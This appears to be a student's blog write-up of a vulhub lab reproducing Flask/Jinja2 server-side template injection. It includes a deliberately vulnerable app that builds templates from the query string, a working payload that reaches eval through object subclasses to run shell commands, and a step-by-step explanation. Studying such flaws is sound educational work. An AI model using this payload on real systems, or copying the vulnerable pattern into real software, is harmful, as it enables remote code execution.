---
title: "Flask SSTI: From Template Injection to Code Execution"
published: 2026-04-28
tags: [CVE, vulhub, study, flask]
category: CVE
draft: false
---

# Overview
Flask is a Python web framework that uses Jinja2 as its template engine. Server-side template injection (SSTI) can occur when an application treats user input as part of the template source. In some cases, this can lead to remote code execution.

> Server-side template injection in a Flask application using Jinja2

**SSTI** occurs when the template engine interprets user-supplied syntax as instructions rather than data.

This study uses Flask because its compact implementation makes the path from template injection to code execution comparatively easy to trace. The objective is to connect the proof of concept to the underlying object traversal rather than stopping at payload execution.

---
# Environment Setup

`docker-compose.yml`
```yml
services:
 web:
   image: vulhub/flask:1.1.1
   volumes:
    -./src:/app
   ports:
    - "8000:8000"
```

```
docker compose up -d
```

The application served its default page at `http://your-ip:8000/`.

The following listing shows the supplied `app.py` file:
```python
from flask import Flask, request
from jinja2 import Template

app = Flask(__name__)

@app.route("/")
def index():
    name = request.args.get('name', 'guest')

    t = Template("Hello " + name)
    return t.render()

if __name__ == "__main__":
    app.run()
```
The handler reads `name` from the request’s `args` and incorporates the value directly into the template source before rendering it. If the parameter is absent, the handler uses `guest`.

---
# Reproduction Results
The initial test examined whether the template engine evaluated an arithmetic expression. I recalled a suggestion from `GPT` roughly a year and a half earlier to use {{7 * 7}} when testing for **SSTI**.
```
http://your-ip:8000/?name={{7*7}}
```

The rendered page displayed the result of the calculation.

<a href="https://imgbb.com/"><img src="https://i.ibb.co/sdB3JhFx/2026-04-28-191916.png" alt="Rendered result of the arithmetic expression" border="0"></a>

The following `PoC` illustrates the evaluation of Python code through `eval()`:

```python
{% for c in [].__class__.__base__.__subclasses__() %}
{% if c.__name__ == 'catch_warnings' %}
  {% for b in c.__init__.__globals__.values() %}
  {% if b.__class__ == {}.__class__ %}
    {% if 'eval' in b.keys() %}
      {{ b['eval']('__import__("os").popen("id").read()') }}
    {% endif %}
  {% endif %}
  {% endfor %}
{% endif %}
{% endfor %}
```
The next screenshot shows the response when the template was supplied as the `name` parameter in the URL.

<a href="https://ibb.co/pBHbNh06"><img src="https://i.ibb.co/KptbBK0c/2026-04-28-192159.png" alt="Flask response to the template injection test" border="0"></a>
The response matched the expected result.

---
# Root-Cause Analysis
The nested template directives and Python expressions initially made the `PoC` difficult to follow. I found the compact notation particularly challenging, so I examined each expression separately.

The example accesses Python functionality indirectly because `os.system()` is not directly available in this template context.

---
```python
{% for c in [].__class__.__base__.__subclasses__() %}
```
An empty list belongs to the `list` class. Its base class is `object`. The `subclasses` operation returns the direct subclasses of `object`.

```python
{% if c.__name__ == 'catch_warnings' %}
```
The condition selects the class named `catch_warnings` from the collection. Why this particular class is commonly selected warrants further study.

---
```python
{% for b in c.__init__.__globals__.values() %}
```
The loop examines the values in the global namespace associated with `catch_warnings.__init__`. A function’s `__globals__` attribute is a dictionary representing the global namespace of the module in which the function was defined.

The following example illustrates the attribute:
```python
base_value = 100  # global variable

def my_func():
    return base_value

# of function object __globals__ Check
print(my_func.__globals__['base_value'])
```

---
```python
{% if b.__class__ == {}.__class__ %}
```
The condition compares the class of the current value with the class of an empty dictionary.

```python
{% if 'eval' in b.keys() %}
```
The next condition checks for the `eval` key. Its apparent purpose is to identify a dictionary of built-in functions.

```python
{{ b['eval']('__import__("os").popen("id").read()') }}
```
The expression `b['eval']` appears in the Jinja2 template, while its string argument contains Python code. The template renders the result of that evaluation. The example thus relies on indirect access to built-in functionality rather than a direct call from the template. My original notes attributed this restriction to sandboxing.

---
# Reflections

Completing five case studies in one day proved challenging, particularly with a midterm exam scheduled for the following day. The workload prompted me to reconsider my study habits. I intend to give the remaining articles the attention they require.

Additional Dreamhack case studies will be documented separately.
